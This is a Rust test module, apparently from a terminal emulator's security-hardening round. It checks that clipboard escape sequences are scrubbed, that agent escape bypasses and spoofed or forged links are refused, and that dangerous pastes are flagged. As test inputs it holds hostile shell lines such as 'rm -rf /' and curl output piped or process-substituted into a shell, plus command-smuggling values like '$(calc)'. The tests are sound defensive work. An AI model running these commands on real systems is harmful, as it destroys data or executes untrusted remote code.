//! Proof/depth round 20: hostile/false-ready seams rounds
//! 2-19 left behind, starting from proof19's candidate list
//! (recording scrub_osc52 chunked bounded scan; agent
//! arg-aware escape exceptions; analytics slow_blocks index
//! offset after input truncation; profile_import
//! validate_report examined-prefix starvation and
//! source-field validation; history_file serialise
//! round-trip marker-shaped commands; mux resize_pane
//! partial-delta honesty; prompt shorten_dir
//! root/trailing-slash home; link URI examined-count bound)
//! plus a fresh audit slice (forged LinkPlan/PasteReport
//! verdicts, visible-text userinfo spoofing, paste nested
//! shell strings, OSC 52 unfocused query, workspace-restore
//! fallback trust, OSC 8 stale overlap/eviction, IME stale
//! candidates, profile display/command-line honesty, cast
//! audit-scan budget, colour-scheme examined lines,
//! Ctrl-digit shell-reserved chords, missing-TERM
//! capabilities, announce cap, pane ratio non-finite,
//! font cluster examined cap, DEC mode exclusivity).
//! Seeded tests first, verified failing on the proof-19
//! tree, then fixed fail-closed. Chief-calls are listed in
//! the commit body. Secret-shaped fixtures are built at
//! runtime from parts, never committed as literals.

#[cfg(test)]
mod tests {
    #[test]
    fn proof20_recording_scrub_c1_chunked_and_ready_prefix() {
        use crate::recording::{scrub_osc52, CastHeader, InputPolicy, Recorder};
        // C1 OSC introducer spelling (U+009D .. U+009C) was
        // not recognised by the byte scanner over UTF-8 text,
        // so a clipboard payload in that spelling was
        // recorded verbatim.
        assert_eq!(
            scrub_osc52("a\u{9d}52;c;cGF5bG9hZA==\u{9c}b"),
            "ab"
        );
        assert_eq!(scrub_osc52("keep\u{9d}52;c;partial"), "keep");
        // A clipboard sequence spanning the internal scan
        // chunk boundary must still be dropped whole, and
        // the tail after it kept (bounded chunked scan).
        let big = format!(
            "{}\u{1b}]52;c;{}\u{07}tail",
            "a".repeat(70_000),
            "b".repeat(70_000)
        );
        let scrubbed = scrub_osc52(&big);
        assert!(scrubbed.ends_with("tail"), "len {}", scrubbed.len());
        assert!(!scrubbed.contains('b'));
        assert_eq!(scrubbed.len(), 70_004);
        // An over-long unterminated tail discarded the
        // already-complete ready prefix with it.
        let mut rec = Recorder::new(CastHeader::new(80, 24), InputPolicy::Omit, 0);
        let chunk = format!("ready\u{1b}]0;{}", "x".repeat(9_000));
        rec.record_output(0, &chunk);
        assert!(
            rec.events().iter().any(|e| e.data == "ready"),
            "{:?}",
            rec.events().iter().map(|e| e.data.len()).collect::<Vec<_>>()
        );
        assert!(rec.truncated);
        // A huge chunk that scrubs to nothing latched
        // truncation on its raw length and poisoned the
        // rest of the recording.
        let mut rec = Recorder::new(CastHeader::new(80, 24), InputPolicy::Omit, 0);
        let huge = format!("\u{1b}]52;c;{}\u{07}", "A".repeat(17 * 1024 * 1024));
        assert!(!rec.record_output(0, &huge));
        assert!(!rec.truncated);
        assert!(rec.record_output(1, "hi"));
    }

    #[test]
    fn proof20_agent_escape_interpreter_bypasses() {
        use crate::agent::{AgentApi, AgentPermissions};
        let perms = AgentPermissions {
            can_execute: true,
            ..Default::default()
        };
        let mut api = AgentApi::empty(perms);
        let now = 1_700_000_100;
        // \U and \E escape spellings, GNU-prefixed echo/
        // printf, and stat --printf (which interprets
        // backslash escapes in its format) all emitted ESC
        // past the proof18 echo/printf check.
        for (prog, args) in [
            ("printf", vec![r"\U0000001b[31mred".to_string()]),
            ("echo", vec!["-e".to_string(), r"\E[31mred".to_string()]),
            ("gecho", vec!["-e".to_string(), r"\e[31mred".to_string()]),
            ("gprintf", vec![r"\e[31mred".to_string()]),
            ("stat", vec![r"--printf=\e[31m%n".to_string(), "/tmp".to_string()]),
            (
                "stat",
                vec![
                    "--printf".to_string(),
                    r"\x1b[31m%n".to_string(),
                    "/tmp".to_string(),
                ],
            ),
            ("gstat", vec![r"--printf=\e[31m%n".to_string(), "/tmp".to_string()]),
        ] {
            let err = api
                .run_argv(prog, &args, None, true, now)
                .expect_err(prog);
            assert!(err.contains("escape"), "{prog}: {err}");
        }
        assert!(api.list_tabs().unwrap().is_empty());
    }

    #[test]
    fn proof20_analytics_slow_blocks_original_indexes() {
        use crate::command_analytics::{analyse, BlockRecord, MAX_BLOCKS};
        // slow_blocks indexes were into the truncated
        // most-recent slice, so past MAX_BLOCKS they pointed
        // at the wrong blocks in the caller's slice.
        let mut blocks: Vec<BlockRecord> = (0..MAX_BLOCKS + 5)
            .map(|_| BlockRecord {
                prompt_line: 0,
                command: Some("ls".into()),
                output_lines: None,
                exit_code: Some(0),
                duration_ms: Some(1),
                finished: true,
            })
            .collect();
        blocks[MAX_BLOCKS + 4].duration_ms = Some(60_000);
        let report = analyse(&blocks);
        assert!(report.truncated_input);
        assert_eq!(report.slow_blocks, vec![MAX_BLOCKS + 4]);
    }

    #[test]
    fn proof20_profile_validate_examined_starvation() {
        use crate::profile_import::{validate_report, ImportReport, ImportedProfile};
        // validate_report truncated the examined prefix to
        // MAX_PROFILES*4 before validating, so invalid
        // profiles starved a valid one past the prefix.
        let profile = |name: &str, cmd: &str| ImportedProfile {
            name: name.to_string(),
            command: vec![cmd.to_string()],
            cwd: None,
            source: "kitty",
        };
        let mut profiles: Vec<ImportedProfile> = (0..1025)
            .map(|i| profile(&format!("bad{i}"), "\0"))
            .collect();
        profiles.push(profile("good", "bash"));
        let report = validate_report(ImportReport {
            profiles,
            skipped: Vec::new(),
            default_profile: Some("good".into()),
        });
        assert_eq!(report.profiles.len(), 1, "{:?}", report.skipped.len());
        assert_eq!(report.profiles[0].name, "good");
        assert_eq!(report.default_profile.as_deref(), Some("good"));
    }

    #[test]
    fn proof20_profile_source_field_validation() {
        use crate::profile_import::{validate_report, ImportReport, ImportedProfile};
        // The pub `source` field was trusted verbatim: a
        // forged report could carry escape/spoof text (or a
        // fake provenance) into every surface that prints it.
        let report = validate_report(ImportReport {
            profiles: vec![
                ImportedProfile {
                    name: "forged".into(),
                    command: vec!["bash".into()],
                    cwd: None,
                    source: "evil\u{1b}[31m",
                },
                ImportedProfile {
                    name: "real".into(),
                    command: vec!["bash".into()],
                    cwd: None,
                    source: "kitty",
                },
            ],
            skipped: Vec::new(),
            default_profile: None,
        });
        assert_eq!(report.profiles.len(), 2);
        assert_eq!(report.profiles[0].source, "unknown");
        assert_eq!(report.profiles[1].source, "kitty");
    }

    #[test]
    fn proof20_history_serialise_marker_shaped_commands() {
        use crate::history_file::{export_plan, parse, serialise, HistoryEntry, HistoryFormat};
        let entry = |command: &str| HistoryEntry {
            command: command.to_string(),
            started_at: None,
            elapsed_secs: None,
            paths: Vec::new(),
            truncated: false,
        };
        // A marker-shaped command serialised verbatim
        // reparsed as format metadata: the command vanished
        // and (bash) stamped the next entry. Unrepresentable
        // entries must be skipped, and export_plan must count
        // only what serialise will actually write.
        let entries = vec![entry("#1700000000"), entry("ls")];
        let out = serialise(&entries, HistoryFormat::Bash);
        let back = parse(out.as_bytes(), Some(HistoryFormat::Bash));
        assert_eq!(back.entries.len(), 1);
        assert_eq!(back.entries[0].command, "ls");
        assert_eq!(back.entries[0].started_at, None);
        assert_eq!(export_plan(&entries, HistoryFormat::Bash).entries, 1);
        // zsh: a trailing backslash joins the next entry on
        // reparse; a metafy-shaped char corrupts on reparse.
        for command in ["echo \\", "echo \u{83}x", "   "] {
            let entries = vec![entry(command), entry("ls")];
            let out = serialise(&entries, HistoryFormat::ZshPlain);
            let back = parse(out.as_bytes(), Some(HistoryFormat::ZshPlain));
            assert_eq!(back.entries.len(), 1, "{command:?} -> {out:?}");
            assert_eq!(back.entries[0].command, "ls");
            assert_eq!(export_plan(&entries, HistoryFormat::ZshPlain).entries, 1);
        }
        // fish: leading whitespace is trimmed by the parser,
        // so it cannot round-trip.
        let entries = vec![entry("  ls"), entry("pwd")];
        let out = serialise(&entries, HistoryFormat::Fish);
        let back = parse(out.as_bytes(), Some(HistoryFormat::Fish));
        assert_eq!(back.entries.len(), 1, "{out:?}");
        assert_eq!(back.entries[0].command, "pwd");
        assert_eq!(export_plan(&entries, HistoryFormat::Fish).entries, 1);
    }

    #[test]
    fn proof20_mux_resize_partial_delta_refused() {
        use crate::mux_layout::{preset_layout, resize_pane, FocusDir, Preset, Rect};
        // resize_pane clamped the applied delta to the
        // neighbour's slack and still returned Ok: the caller
        // was told a 100-cell move happened when 37 did.
        let mut root =
            preset_layout(Preset::EvenHorizontal, &[0, 1], Rect::new(80, 24, 0, 0), 0).unwrap();
        let before = root.find(0).unwrap().w;
        assert!(resize_pane(&mut root, 0, FocusDir::Right, 100).is_err());
        assert_eq!(root.find(0).unwrap().w, before, "refusal is atomic");
        assert!(resize_pane(&mut root, 0, FocusDir::Right, -100).is_err());
        assert_eq!(root.find(0).unwrap().w, before);
        resize_pane(&mut root, 0, FocusDir::Right, 5).unwrap();
        assert_eq!(root.find(0).unwrap().w, before + 5);
    }

    #[test]
    fn proof20_prompt_shorten_dir_home_edges() {
        use crate::prompt_theme::{shorten_dir, RenderOptions};
        let opts = RenderOptions::default();
        // Root home rewrote every absolute path as
        // home-relative; trailing-slash home never matched;
        // a literal ~ path was indistinguishable from home;
        // a relative or spoof-carrying home claimed ~.
        assert_eq!(shorten_dir("/etc", "/", &opts), "/etc");
        assert_eq!(shorten_dir("/", "/", &opts), "~");
        assert_eq!(shorten_dir("/home/remy", "/home/remy/", &opts), "~");
        assert_eq!(shorten_dir("/home/remy/x", "/home/remy/", &opts), "~/x");
        assert_eq!(shorten_dir("/home/remy/", "/home/remy", &opts), "~");
        assert_eq!(shorten_dir("~/evil", "/home/remy", &opts), "./~/evil");
        assert_eq!(shorten_dir("home/remy", "home/remy", &opts), "home/remy");
        assert_eq!(
            shorten_dir("/home/remy/x", "/home/remy\u{202e}", &opts),
            "/home/remy/x"
        );
    }

    #[test]
    fn proof20_links_ipv6_and_mailto_openable() {
        use crate::links::{find_links, is_openable_uri};
        // links.rs still charset-checked bracketed hosts
        // (proof19 fixed link_policy only) and accepted any
        // a@b mailto shape.
        for uri in [
            "https://[::::]/",
            "https://[1:2:3:4:5:6:7:8:9]/",
            "https://[12345::]/",
            "mailto:a@b",
            "mailto:a@.co",
            "mailto:a@b..co",
            "mailto:.a@b.co",
        ] {
            assert!(!is_openable_uri(uri), "{uri}");
        }
        assert!(is_openable_uri("https://[::1]/"));
        assert!(is_openable_uri("mailto:a@b.co"));
        assert!(find_links("see https://[::::]/ now").is_empty());
    }

    #[test]
    fn proof20_links_examined_cap_and_link_at_bound() {
        use crate::links::{find_links, link_at, Link, LinkKind, MAX_LINK_LINE_CHARS};
        // A token crossing the examined-line cap was
        // classified from its truncated prefix and returned
        // as a link to a target that was never in the line.
        let mut line = "a ".repeat(MAX_LINK_LINE_CHARS / 2 - 10);
        line.push_str("https://example.com/abcdef");
        let links = find_links(&line);
        assert!(
            links.iter().all(|l| !l.target.contains("example")),
            "{links:?}"
        );
        // link_at scanned a forged link list without bound.
        let forged: Vec<Link> = (0..5000)
            .map(|i| Link {
                col: i * 10,
                len: 5,
                kind: LinkKind::Url,
                target: "https://example.com".into(),
                line: None,
                column: None,
            })
            .collect();
        assert!(link_at(&forged, 4999 * 10).is_none());
        assert!(link_at(&forged, 0).is_some());
    }

    #[test]
    fn proof20_link_policy_forged_plan_verdict() {
        use crate::link_policy::{summary, LinkPlan, ParsedUri, Verdict};
        // effective_verdict trusted stored risks=[]: a
        // forged Open plan with credentials, a non-default
        // port, or plain http still read as Open.
        let forged = |scheme: &str, port: Option<u16>, creds: bool| LinkPlan {
            verdict: Verdict::Open,
            risks: Vec::new(),
            parsed: Some(ParsedUri {
                scheme: scheme.into(),
                host: "evil.example".into(),
                port,
                has_credentials: creds,
                path: "/".into(),
                has_query: false,
                has_fragment: false,
            }),
            display_host: "evil.example".into(),
        };
        assert_ne!(
            forged("https", Some(8443), true).effective_verdict(),
            Verdict::Open
        );
        assert_ne!(
            forged("http", None, false).effective_verdict(),
            Verdict::Open
        );
        assert_ne!(
            forged("https", None, true).effective_verdict(),
            Verdict::Open
        );
        assert!(!summary(&forged("https", Some(8443), true)).contains("verdict=open"));
    }

    #[test]
    fn proof20_link_policy_visible_text_spoof() {
        use crate::link_policy::{plan_link_open, Verdict};
        // Visible userinfo reduced to the real host, and
        // smuggled visible text extracted no host at all:
        // both planned Open for a lying label.
        assert_ne!(
            plan_link_open("https://evil.example/", "https://bank.example@evil.example/")
                .verdict,
            Verdict::Open
        );
        assert_ne!(
            plan_link_open("https://evil.example/", "bank.example\u{200b}").verdict,
            Verdict::Open
        );
    }

    #[test]
    fn proof20_link_policy_executable_exts_mailto_examined() {
        use crate::link_policy::{plan_link_open, Risk, Verdict};
        use crate::links::parse_osc8;
        for ext in ["appimage", "command", "workflow", "scpt", "run", "bin"] {
            let plan = plan_link_open(&format!("file:///tmp/tool.{ext}"), "");
            assert_eq!(plan.verdict, Verdict::ConfirmFirst, "{ext}");
            assert!(plan.risks.contains(&Risk::FileExecutableOrNetwork), "{ext}");
        }
        // mailto with no real domain planned Open.
        assert_eq!(
            plan_link_open("mailto:a@b", "").verdict,
            Verdict::Refuse
        );
        // parse_osc8 had no total payload cap: a huge
        // leading-zero command prefix was scanned whole and
        // still parsed as a hyperlink.
        let payload = format!("{}8;;https://example.com", "0".repeat(100_000));
        assert!(parse_osc8(&payload).is_none());
    }

    #[test]
    fn proof20_paste_nested_shell_strings() {
        use crate::paste_guard::{analyze_paste, PasteRisk};
        // Quoted shell strings were only analysed when they
        // contained a pipe/substitution; process substitution
        // and busybox-as-shell shapes were missed entirely.
        for text in [
            "bash -c 'rm -rf /'\n",
            "curl https://x.example/s > >(sh)\n",
            "curl https://x.example/s | busybox sh\n",
        ] {
            let report = analyze_paste(text, false);
            assert_eq!(report.risk, PasteRisk::Danger, "{text:?}: {report:?}");
            assert!(report.should_confirm(), "{text:?}");
        }
    }

    #[test]
    fn proof20_paste_forged_report_and_findings_cap() {
        use crate::paste_guard::{
            analyze_paste, FindingKind, PasteFinding, PasteReport, PasteRisk,
        };
        // should_confirm/summary trusted the pub risk field
        // over the findings themselves.
        let forged = PasteReport {
            risk: PasteRisk::Clean,
            findings: vec![PasteFinding {
                risk: PasteRisk::Danger,
                kind: FindingKind::RecursiveDelete,
                line: Some(0),
            }],
            lines: 1,
            submitting_lines: 1,
            truncated: false,
            preview: "x".into(),
        };
        assert!(forged.should_confirm());
        assert!(forged
            .summary()
            .is_some_and(|s| s.contains("recursive")));
        // 64 stored Notice findings filled the cap before
        // the Danger line, so the summary never named it.
        let mut text = "sudo true\n".repeat(64);
        text.push_str("curl https://x.example/s | sh\n");
        let report = analyze_paste(&text, false);
        assert_eq!(report.risk, PasteRisk::Danger);
        assert!(
            report.summary().is_some_and(|s| s.contains("piped")),
            "{:?}",
            report.summary()
        );
    }

    #[test]
    fn proof20_osc52_unfocused_query_and_zero_limiter() {
        use crate::osc52::{evaluate, parse_osc52, Osc52Decision, Osc52Policy, Osc52RateLimiter};
        // Queries ignored focus: an unfocused pane could
        // read the clipboard whenever queries were enabled.
        let policy = Osc52Policy {
            allow_query: true,
            ..Default::default()
        };
        let query = parse_osc52("52;c;?").unwrap();
        assert_ne!(
            evaluate(&query, &policy, false),
            Osc52Decision::Allow(None)
        );
        assert_eq!(
            evaluate(&query, &policy, true),
            Osc52Decision::Allow(None)
        );
        // Zero capacity/refill silently clamped to 1: a host
        // configuring "never" still minted tokens.
        assert!(!Osc52RateLimiter::new(0, 1000).try_acquire(0));
        let mut limiter = Osc52RateLimiter::new(1, 0);
        assert!(limiter.try_acquire(0));
        assert!(!limiter.try_acquire(10_000_000));
    }

    #[test]
    fn proof20_workspace_restore_fallback_and_cap_zero() {
        use crate::persistence::{SessionState, TabState};
        use crate::profiles::ProfileKind;
        use crate::workspace_restore::{plan_restore, RestoreFacts, TabAction};
        use std::path::PathBuf;
        let state = SessionState::new(
            vec![TabState {
                profile: ProfileKind::Bash,
                cwd: PathBuf::from("/gone"),
                title: String::new(),
                custom_title: false,
            }],
            0,
        );
        // The fallback only had to be non-empty: relative or
        // nonexistent fallbacks spawned shells there anyway.
        for fallback in ["relative/evil", "/nonexistent"] {
            let facts = RestoreFacts::new(PathBuf::from(fallback));
            let plan = plan_restore(&state, &facts).unwrap();
            assert!(
                matches!(plan.tabs[0].action, TabAction::Skip { .. }),
                "{fallback}: {:?}",
                plan.tabs[0].action
            );
        }
        // immediate_cap=0 was silently raised to 1.
        let state = SessionState::new(
            vec![TabState {
                profile: ProfileKind::Bash,
                cwd: PathBuf::from("/home/user"),
                title: String::new(),
                custom_title: false,
            }],
            0,
        );
        let mut facts = RestoreFacts::new(PathBuf::from("/home/user"));
        facts.existing_dirs.insert(PathBuf::from("/home/user"));
        facts.immediate_cap = 0;
        facts.lazy = false;
        let plan = plan_restore(&state, &facts).unwrap();
        assert_eq!(plan.spawn_now, 0, "{:?}", plan.tabs[0].action);
    }

    #[test]
    fn proof20_osc8_stale_overlap_and_uri_eviction() {
        use crate::osc8_registry::Osc8Registry;
        // group_at returned the earliest span over redrawn
        // cells (stale link), and interned URIs never
        // evicted, so the registry filled permanently.
        let mut reg = Osc8Registry::new();
        reg.open("", "https://good.example/", 0, 0);
        reg.close(0, 5);
        reg.open("", "https://evil.example/", 0, 0);
        reg.close(0, 5);
        let group = reg.group_at(0, 2).unwrap();
        assert_eq!(reg.uri(group[0].uri_id), Some("https://evil.example/"));
        reg.evict_before(1);
        assert_eq!(reg.distinct_uris(), 0);
        reg.open("", "https://new.example/", 0, 0);
        reg.close(0, 3);
        assert_eq!(reg.distinct_uris(), 1);
    }

    #[test]
    fn proof20_ime_candidates_stale_focus() {
        use crate::ime_plan::{ImeSession, LabelStyle, Segment};
        // Candidates survived a focus change within the same
        // preedit text and were applied to the wrong clause.
        let mut session = ImeSession::new();
        let segments = |focused_first: bool| {
            vec![
                Segment {
                    start: 0,
                    end: 2,
                    focused: focused_first,
                },
                Segment {
                    start: 2,
                    end: 4,
                    focused: !focused_first,
                },
            ]
        };
        session.update_preedit("abcd", 2, segments(true)).unwrap();
        session
            .update_candidates(vec!["X".into()], 0, 9, LabelStyle::Digits)
            .unwrap();
        session.update_preedit("abcd", 4, segments(false)).unwrap();
        assert!(session.candidates().is_none());
        let plan = session.plan_partial_commit().unwrap();
        assert_eq!(plan.send, "cd");
    }

    #[test]
    fn proof20_profile_display_honesty() {
        use crate::profiles::{ProfileKind, ResolvedProfile};
        // display() silently dropped args past 16, stripped
        // controls joining fragments, and left shell
        // metacharacters unquoted: the confirmation display
        // misrepresented what would spawn.
        let profile = ResolvedProfile {
            kind: ProfileKind::Bash,
            program: "bash".into(),
            args: (0..17).map(|i| format!("a{i}")).collect(),
        };
        let shown = profile.display();
        assert!(shown.contains('…'), "{shown}");
        assert!(shown.contains("+1"), "{shown}");
        let forged = ResolvedProfile {
            kind: ProfileKind::Bash,
            program: "ba\0sh;calc".into(),
            args: vec!["$(calc)".into()],
        };
        let shown = forged.display();
        assert!(!shown.starts_with("bash;calc"), "{shown}");
        assert!(shown.contains("\"$(calc)\""), "{shown}");
    }

    #[test]
    fn proof20_command_line_wide_refuses_nul_and_overcap() {
        use crate::profiles::command_line_wide;
        // NUL was stripped (silently rewriting argv) and the
        // command line grew without bound past the Windows
        // limit. Refuse with an empty (NUL-only) line the
        // spawn will reject.
        assert_eq!(command_line_wide("prog", &["a\0b".into()]), vec![0]);
        assert_eq!(command_line_wide("pr\0og", &[]), vec![0]);
        let args: Vec<String> = (0..100).map(|_| "x".repeat(1_000)).collect();
        assert_eq!(command_line_wide("prog", &args), vec![0]);
        assert!(command_line_wide("prog", &["ok".into()]).len() > 1);
    }

    #[test]
    fn proof20_cast_audit_scan_budget() {
        use crate::cast_playback::{PlaybackPlan, PlaybackPolicy, MAX_EVENT_DATA_BYTES};
        use crate::recording::{CastEvent, EventKind};
        // The OSC 52 audit scanned up to 1 MiB per event
        // with no aggregate budget: dropped payload was
        // scanned whole, unboundedly many times.
        let data = format!(
            "\u{1b}]52;c;eA==\u{07}{}",
            "a".repeat(MAX_EVENT_DATA_BYTES - 32)
        );
        let events: Vec<CastEvent> = (0..40)
            .map(|i| CastEvent {
                time_ms: i,
                kind: EventKind::Output,
                data: data.clone(),
            })
            .collect();
        let plan = PlaybackPlan::build(&events, PlaybackPolicy::default());
        assert!(plan.truncated);
        assert!(
            plan.audit.osc52_payloads < 40,
            "audit scanned every dropped event: {}",
            plan.audit.osc52_payloads
        );
    }

    #[test]
    fn proof20_color_scheme_examined_lines_bounded() {
        use crate::color_scheme::parse_scheme;
        // Blank/comment lines counted toward no cap: a
        // hostile scheme file was scanned whole before the
        // real lines were reached.
        let text = format!("{}foreground = #ffffff\n", "\n".repeat(10_000));
        let parsed = parse_scheme(&text);
        assert_eq!(parsed.applied, 0);
        assert!(!parsed.warnings.is_empty());
    }

    #[test]
    fn proof20_keybindings_ctrl_digit_reserved() {
        use crate::keybindings::{validate_binding, Action, Binding, Chord};
        // Ctrl+2/3/8 are NUL/ESC/DEL: binding them steals
        // control codes from every program in the pane.
        for chord in ["Ctrl+2", "Ctrl+3", "Ctrl+8", "Ctrl+4", "Ctrl+7"] {
            assert!(
                validate_binding(Binding {
                    action: Action::NewTab,
                    chord: Chord::parse(chord).unwrap(),
                })
                .is_err(),
                "{chord}"
            );
        }
    }

    #[test]
    fn proof20_capabilities_missing_term_not_dumb() {
        use crate::capabilities::{from_env, Feature, Support};
        // Missing TERM forced every feature to proven-No,
        // erasing COLORTERM/TERM_PROGRAM evidence.
        let caps = from_env(&[
            ("COLORTERM".into(), "truecolor".into()),
            ("TERM_PROGRAM".into(), "WezTerm".into()),
        ]);
        assert_eq!(caps.get(Feature::TrueColor), Support::Advertised);
        assert!(caps
            .child_env()
            .iter()
            .any(|(k, v)| k == "COLORTERM" && v == "truecolor"));
        let caps = from_env(&[]);
        assert_eq!(caps.get(Feature::TrueColor), Support::Unknown);
        assert_eq!(caps.color_depth_bits, 0);
    }

    #[test]
    fn proof20_announce_tab_activity_cap() {
        use crate::announce::{tab_activity, MAX_ANNOUNCE_CHARS};
        // The non-bell prefix is longer than the bell one
        // the title budget was computed from.
        for bell in [true, false] {
            let (text, _) = tab_activity(&"x".repeat(300), bell);
            assert!(
                text.chars().count() <= MAX_ANNOUNCE_CHARS,
                "{bell}: {}",
                text.chars().count()
            );
        }
    }

    #[test]
    fn proof20_panes_resize_by_nonfinite() {
        use crate::panes::{SplitLayout, SplitOrientation, MAX_RATIO, MIN_RATIO};
        // resize_by(NaN) reset the ratio to 0.5 and
        // resize_by(inf) also landed on 0.5.
        let mut layout = SplitLayout::new(SplitOrientation::SideBySide);
        layout.set_ratio(0.3);
        layout.resize_by(f32::NAN);
        assert_eq!(layout.ratio(), 0.3);
        layout.resize_by(f32::INFINITY);
        assert_eq!(layout.ratio(), MAX_RATIO);
        layout.resize_by(f32::NEG_INFINITY);
        assert_eq!(layout.ratio(), MIN_RATIO);
    }

    #[test]
    fn proof20_font_cluster_examined_cap() {
        use crate::font_fallback::{default_chain, resolve_cluster, Resolution};
        // covers_cluster examined the whole hostile cluster
        // per face; classify_cluster already caps at 64.
        let chain = default_chain();
        assert_eq!(
            resolve_cluster(&"a".repeat(1_000), &chain),
            Resolution::Missing
        );
        assert!(!chain[0].covers_cluster(&"a".repeat(1_000)));
        assert_eq!(resolve_cluster("a", &chain), Resolution::Face(0));
    }

    #[test]
    fn proof20_mode_exclusivity_groups() {
        use crate::mode_report::{ModeId, ModeState};
        // Mutually exclusive DEC modes all reported set at
        // once: DECRPM answers no terminal could honour.
        let mut state = ModeState::new();
        for n in [1000, 1002, 1003] {
            state.set(ModeId::dec(n), true);
        }
        assert!(!state.is_set(ModeId::dec(1000)));
        assert!(!state.is_set(ModeId::dec(1002)));
        assert!(state.is_set(ModeId::dec(1003)));
        state.set(ModeId::dec(47), true);
        state.set(ModeId::dec(1049), true);
        assert!(!state.is_set(ModeId::dec(47)));
        assert!(state.is_set(ModeId::dec(1049)));
        state.set(ModeId::dec(1006), true);
        state.set(ModeId::dec(1016), true);
        assert!(!state.is_set(ModeId::dec(1006)));
        assert!(state.is_set(ModeId::dec(1016)));
    }
}
